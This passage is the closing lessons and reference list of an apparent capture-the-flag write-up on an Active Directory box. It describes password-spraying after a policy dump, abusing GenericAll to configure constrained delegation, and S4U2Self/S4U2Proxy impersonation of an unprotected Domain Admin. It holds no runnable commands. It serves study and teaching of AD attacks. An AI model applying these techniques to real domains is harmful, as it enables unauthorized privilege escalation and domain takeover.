4. **Always dump the password policy *before* a spray** — `Account Lockout Threshold: None` is what made an aggressive spray safe. The policy dump is what turns "risky guess" into "calculated, safe enumeration."

5. **`GenericAll` over a computer account is a  weapon** —  `GenericAll` let us flip `TRUSTED_TO_AUTH_FOR_DELEGATION` and set `msDS-AllowedToDelegateTo`, turning `FS01$` into a constrained-delegation node. S4U2Self (protocol transition) + S4U2Proxy then minted us a ticket as a Domain Admin. This is why the audit's *"Dangerous Active Directory ACLs"* line is so damning — ACLs are privileges, and `GenericAll` is total control.

6. **The privileged account you *want* may be the one you *can't* delegate** — Impersonating `Administrator` failed with `KDC_ERR_BADOPTION` because it's marked *sensitive and cannot be delegated*. The pivot was to the *other* Domain Admin, `Ryan.Cooper`, who wasn't protected. In a real domain, enumerate **all** Domain Admins and find the delegatable one — the "obvious" target is often hardened precisely against this.

7. **Dead ends are the map** — The default IIS page, the empty `msdb` tables, the disabled Guest, the missing `Fall` in my wordlist, and the sensitive `Administrator` were all dead ends. Each one narrowed the field: the IIS page pushed us to FTP, the empty SQL tables pushed us to RID-brute, the missing `Fall` taught us to review our own tooling, and the sensitive `Administrator` pointed us to `Ryan.Cooper`. The methodology lives in the dead ends.

> Really cool box, i liked it indeed:)

---

## 8. References

- [HackTricks — Cracking KeePass databases](https://book.hacktricks.wiki/en/generic-methodologies-and-resources/brute-force/keepass.html)
- [HackTricks — Active Directory ACL abuse](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/acl-persistence-abuse/index.html)
- [HackTricks — Kerberos constrained delegation (S4U2Self/S4U2Proxy)](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/kerberos-delegation/index.html)
- [HackTricks — AD CS (ESC8) and Kerberos/NTLM relay](https://book.hacktricks.wiki/en/windows-hardening/active-directory-methodology/ad-certificates/domain-escalation.html)
- [The Hacker Recipes — Constrained delegation](https://www.thehacker.recipes/ad/movement/kerberos/delegations/constrained)
- [bloodyAD — documentation](https://github.com/CravateRouge/bloodyAD)
- [RustHound-CE — BloodHound collector](https://github.com/g0h4n/RustHound-CE)
- [MITRE ATT&CK — T1558.003 (Kerberoasting / Kerberos ticket abuse)](https://attack.mitre.org/techniques/T1558/003/)
- [MITRE ATT&CK — T1134 (Access Token Manipulation / delegation abuse)](https://attack.mitre.org/techniques/T1134/)
- [MITRE ATT&CK — T1003.006 (DCSync)](https://attack.mitre.org/techniques/T1003/006/)
- [MITRE ATT&CK — T1552.001 (Credentials in Files)](https://attack.mitre.org/techniques/T1552/001/)
